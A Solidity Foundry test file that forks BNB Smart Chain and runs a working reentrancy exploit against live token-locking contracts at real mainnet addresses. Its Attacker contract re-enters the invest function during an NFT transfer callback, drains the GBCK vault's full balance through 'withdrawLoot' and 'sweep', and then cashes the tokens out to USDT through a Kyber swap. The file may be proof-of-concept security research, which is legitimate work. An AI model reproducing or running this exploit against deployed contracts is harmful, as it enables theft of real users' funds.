// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";

interface IERC20 { function balanceOf(address) external view returns (uint256); function approve(address,uint256) external returns (bool); function transfer(address,uint256) external returns (bool); function decimals() external view returns (uint8); }
interface ILDN { function safeTransferFrom(address,address,uint256,bytes calldata) external; function ownerOf(uint256) external view returns(address); function totalSupply() external view returns(uint256); function poolIdToProvider(uint256) external view returns(address); }
interface IVM { function nonces(address) external view returns(uint256); }
interface IDisp {
  struct Builder { address simpleProvider; uint256[] params; }
  struct MessageStruct { uint256 poolId; address receiver; uint256 validUntil; Builder[] data; }
  function createNewPool(address[] calldata,uint256[] calldata,bytes calldata) external returns(uint256);
  function dispenseLock(MessageStruct calldata,bytes calldata) external;
  function MESSAGE_TYPEHASH() external view returns(bytes32);
  function BUILDER_TYPEHASH() external view returns(bytes32);
}
interface IInvest { function invest(uint256,uint256,uint256,bytes calldata) external; function INVEST_TYPEHASH() external view returns(bytes32); function getNonce(uint256,address) external view returns(uint256); }
interface IV2Router { function getAmountsIn(uint,address[] calldata) external view returns(uint[] memory); function swapExactETHForTokens(uint,address[] calldata,address,uint) external payable returns(uint[] memory); }
interface IV2Pair { function getReserves() external view returns(uint112,uint112,uint32); }

contract Attacker {
  address constant LDN=0x3d2C83bbBbfB54087d46B80585253077509c21AE;
  address constant INV=0x80E7DCA0B053D044B0ff477C48e891B0aF01d545;
  address public owner; bool public armed; bool public didInvest; uint256 public targetPool; uint256 public investAmount; uint256 public validUntil; bytes public investSig;
  constructor(){owner=msg.sender;}
  function arm(uint256 p,uint256 a,uint256 vu,bytes calldata s) external { require(msg.sender==owner); targetPool=p;investAmount=a;validUntil=vu;investSig=s;armed=true; }
  function onERC721Received(address,address,uint256,bytes calldata) external returns(bytes4){ if(armed&&!didInvest){didInvest=true; IInvest(INV).invest(targetPool,investAmount,validUntil,investSig);} return bytes4(0x150b7a02); }
  function approve(address t,address s,uint256 a) external { require(msg.sender==owner); IERC20(t).approve(s,a); }
  function withdrawLoot(uint256 id) external { require(msg.sender==owner); ILDN(LDN).safeTransferFrom(address(this),LDN,id,""); }
  function sweep(address t,address to) external { require(msg.sender==owner); IERC20(t).transfer(to,IERC20(t).balanceOf(address(this))); }
}

contract GbckFreshTest is Test {
  address constant LDN=0x3d2C83bbBbfB54087d46B80585253077509c21AE;
  address constant VM=0xd82C03Bd0543b567C9CeC7B822373be2B167f00F;
  address constant DISP=0x93441BF11A3Cc2352253013990d68F5A2b1EC3ed;
  address constant INV=0x80E7DCA0B053D044B0ff477C48e891B0aF01d545;
  address constant WBNB=0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
  address constant QAN=0xF19f61BC9A2348A2fbc21209DDDbBCE2B98779a4;
  address constant GBCK=0xdf5c227aB75D309D46fB9Df0F7Fa043e4534d2aB;
  address constant USDT=0x55d398326f99059fF775485246999027B3197955;
  address constant ROUTERV2=0x10ED43C718714eb63d5aA57B78B54704E256024E;
  address constant GBCK_VAULT=0x78b6300127110c2F9A0eeD81CF3c8a6a8Bed7Cd6;
  address constant QAN_VAULT=0x8F33D1512FA3215680e63037355DC74Cc3CB407c;
  address constant KYBER=0x6131B5fae19EA4f9D964eAc0408E4408b66337b5;
  uint256 pk=0x7f15C3B9A84E2d6F1B0C9e4a2D7f8B6c3a1E5D9f2b7c4a8e1d6f3b9c2a5e7d41;
  address alice;
  function setUp() public {
    vm.createSelectFork("https://bsc-rpc.publicnode.com", 142302978);
    alice=vm.addr(pk); vm.deal(alice,0.01 ether);
  }
  function eip712Domain(string memory name,string memory version,address verifying) internal view returns(bytes32){ return keccak256(abi.encode(keccak256("EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)"),keccak256(bytes(name)),keccak256(bytes(version)),block.chainid,verifying)); }
  function sign(uint256 k,bytes32 d) internal pure returns(bytes memory){ (uint8 v,bytes32 r,bytes32 s)=vm.sign(k,d); return abi.encodePacked(r,s,v); }
  function vaultDepositSig(uint256 k,address token,uint256 amount,uint256 nonce) internal pure returns(bytes memory){ bytes32 inner=keccak256(abi.encodePacked(token,amount,nonce)); return sign(k,keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32",inner))); }
  function dispenserSig(uint256 k,uint256 poolId,address receiver,uint256 validUntil,address sp,uint256[] memory params) internal view returns(bytes memory){
    bytes32 bh=keccak256(abi.encode(IDisp(DISP).BUILDER_TYPEHASH(),sp,keccak256(abi.encodePacked(params))));
    bytes32 buildersHash=keccak256(abi.encodePacked(bh));
    bytes memory data=abi.encodePacked(IDisp(DISP).MESSAGE_TYPEHASH(),poolId,abi.encode(receiver),validUntil,buildersHash);
    return sign(k,keccak256(abi.encodePacked("\x19\x01",eip712Domain("DispenserProvider","1",DISP),keccak256(data))));
  }
  function investSig(uint256 k,uint256 poolId,address user,uint256 amount,uint256 validUntil,uint256 nonce) internal view returns(bytes memory){
    bytes memory data=abi.encodePacked(IInvest(INV).INVEST_TYPEHASH(),abi.encode(poolId,user,amount,validUntil,nonce));
    return sign(k,keccak256(abi.encodePacked("\x19\x01",eip712Domain("InvestProvider","1",INV),keccak256(data))));
  }
  function acquire() internal returns(uint256 qanBought,uint256 gbckBought,uint256 bnbSpent,uint256 qanCost,uint256 gbckCost) {
    uint256 L=IERC20(GBCK).balanceOf(GBCK_VAULT);
    address[] memory pathQ=new address[](2); pathQ[0]=WBNB; pathQ[1]=QAN;
    uint256 qanIn=IPancakeRouterLike(ROUTERV2).getAmountsIn(2*L,pathQ)[0];
    vm.startPrank(alice);
    uint256[] memory a1=IV2Router(ROUTERV2).swapExactETHForTokens{value:qanIn}(0,pathQ,alice,block.timestamp);
    qanBought=a1[1];
    // Seed GBCK: V2 pair is blacklisted, acquire via Kyber (pancake-infinity-cl) using 0.001 USDT bought on V2
    address[] memory pathU=new address[](2); pathU[0]=WBNB; pathU[1]=USDT;
    uint256 usdtCost=IPancakeRouterLike(ROUTERV2).getAmountsIn(1e15,pathU)[0];
    IV2Router(ROUTERV2).swapExactETHForTokens{value:usdtCost}(0,pathU,alice,block.timestamp);
    IERC20(USDT).approve(KYBER,type(uint256).max);
    string memory jsSeed=vm.readFile("kyber_build_seed_gbck.json");
    bytes memory cdSeed=vm.parseJsonBytes(jsSeed,".data.data");
    (bool okSeed,)=KYBER.call(cdSeed);
    require(okSeed,"seed kyber failed");
    gbckBought=IERC20(GBCK).balanceOf(alice);
    vm.stopPrank();
    bnbSpent=qanIn+usdtCost; qanCost=qanIn; gbckCost=usdtCost;
  }
  function exploit(bool armIt) internal returns(uint256 P1,uint256 L,uint256 gasUsed) {
    uint256 g0=gasleft();
    L=IERC20(GBCK).balanceOf(GBCK_VAULT);
    require(IERC20(QAN).balanceOf(alice)>=2*L,"not enough QAN");
    require(IERC20(GBCK).balanceOf(alice)>=1,"need 1 wei GBCK seed");
    vm.startPrank(alice);
    IERC20(QAN).approve(VM,type(uint256).max); IERC20(GBCK).approve(VM,type(uint256).max);
    Attacker attacker=new Attacker();
    IERC20(QAN).transfer(address(attacker),L);
    attacker.approve(QAN,INV,type(uint256).max);
    uint256 validUntil=block.timestamp+1 days;
    uint256 nonce0=IVM(VM).nonces(alice);
    address[] memory addrsT=new address[](2); addrsT[0]=alice; addrsT[1]=QAN;
    uint256[] memory paramsT=new uint256[](1); paramsT[0]=L;
    uint256 dT=IDisp(DISP).createNewPool(addrsT,paramsT,vaultDepositSig(pk,QAN,L,nonce0));
    uint256[] memory invParams=new uint256[](2); invParams[0]=L; invParams[1]=L;
    IDisp.Builder[] memory builders=new IDisp.Builder[](1); builders[0]=IDisp.Builder({simpleProvider:INV,params:invParams});
    IDisp.MessageStruct memory msg1=IDisp.MessageStruct({poolId:dT,receiver:alice,validUntil:validUntil,data:builders});
    IDisp(DISP).dispenseLock(msg1,dispenserSig(pk,dT,alice,validUntil,INV,invParams));
    uint256 S=ILDN(LDN).totalSupply()-1;
    require(S==dT+1,"S");
    uint256 nonce1=IVM(VM).nonces(alice);
    address[] memory addrsU=new address[](2); addrsU[0]=address(attacker); addrsU[1]=GBCK;
    uint256[] memory paramsU=new uint256[](1); paramsU[0]=1;
    uint256 dU=IDisp(DISP).createNewPool(addrsU,paramsU,vaultDepositSig(pk,GBCK,1,nonce1));
    require(dU==S+1,"dU");
    uint256 P=ILDN(LDN).totalSupply();
    if(armIt){ uint256 inonce=IInvest(INV).getNonce(P,address(attacker)); attacker.arm(P,L,validUntil,investSig(pk,P,address(attacker),L,validUntil,inonce)); }
    ILDN(LDN).safeTransferFrom(alice,LDN,S,abi.encode(uint256(1e21),alice));
    P1=P+1;
    vm.stopPrank();
    gasUsed=g0-gasleft();
  }
  function test_fresh_gbck_exploit_and_kyber_exit() public {
    emit log_named_uint("fork block",block.number);
    uint256 L=IERC20(GBCK).balanceOf(GBCK_VAULT);
    emit log_named_uint("GBCK vault before",L);
    (uint256 qanBought,uint256 gbckBought,uint256 bnbSpent,uint256 qanCost,uint256 gbckCost)=acquire();
    emit log_named_uint("BNB spent helper+seed",bnbSpent);
    emit log_named_uint("QAN cost",qanCost);
    emit log_named_uint("GBCK seed cost",gbckCost);
    emit log_named_uint("QAN bought",qanBought);
    emit log_named_uint("GBCK seed bought",gbckBought);
    (uint256 P1,,uint256 gasExploit)=exploit(true);
    emit log_named_uint("exploit phase gas",gasExploit);
    address ownerP1=ILDN(LDN).ownerOf(P1);
    emit log_named_address("P1 owner",ownerP1);
    require(ownerP1!=alice,"ownerP1");
    uint256 vaultBeforeWithdraw=IERC20(GBCK).balanceOf(GBCK_VAULT);
    require(vaultBeforeWithdraw==L+1,"vault after split");
    vm.prank(alice); Attacker(ownerP1).withdrawLoot(P1);
    uint256 gbckInAttacker=IERC20(GBCK).balanceOf(ownerP1);
    emit log_named_uint("attacker GBCK after withdraw",gbckInAttacker);
    require(gbckInAttacker==L,"attacker GBCK");
    vm.prank(alice); Attacker(ownerP1).sweep(GBCK,alice);
    uint256 gb=IERC20(GBCK).balanceOf(alice);
    emit log_named_uint("alice GBCK after sweep",gb);
    emit log_named_uint("GBCK vault after",IERC20(GBCK).balanceOf(GBCK_VAULT));
    string memory js=vm.readFile("kyber_build_gbck.json");
    bytes memory cd=vm.parseJsonBytes(js,".data.data");
    uint256 usdtBefore=IERC20(USDT).balanceOf(alice);
    vm.startPrank(alice);
    IERC20(GBCK).approve(KYBER,type(uint256).max);
    (bool ok,bytes memory ret)=KYBER.call(cd);
    if(!ok){ emit log_named_bytes("kyber revert",ret); }
    require(ok,"kyber swap failed");
    vm.stopPrank();
    uint256 usdtAfter=IERC20(USDT).balanceOf(alice);
    emit log_named_uint("USDT gained",usdtAfter-usdtBefore);
    emit log_named_uint("USDT final",usdtAfter);
    emit log_named_uint("GBCK leftover",IERC20(GBCK).balanceOf(alice));
    emit log_string("SUCCESS fresh GBCK exploit and exit");
  }
  function test_negative_control_no_reentrant_invest() public {
    uint256 L=IERC20(GBCK).balanceOf(GBCK_VAULT);
    acquire();
    (uint256 P1,,)=exploit(false);
    address ownerP1=ILDN(LDN).ownerOf(P1);
    uint256 vaultBefore=IERC20(GBCK).balanceOf(GBCK_VAULT);
    require(vaultBefore==L+1,"vault seeded");
    vm.prank(alice); Attacker(ownerP1).withdrawLoot(P1);
    require(IERC20(GBCK).balanceOf(GBCK_VAULT)==vaultBefore,"vault unchanged");
    require(IERC20(GBCK).balanceOf(ownerP1)==0,"no payout");
    emit log_string("NEGATIVE CONTROL PASS: no reentrant invest => zero GBCK payout, vault unchanged");
  }
}
interface IPancakeRouterLike { function getAmountsIn(uint,address[] calldata) external view returns(uint[] memory); }
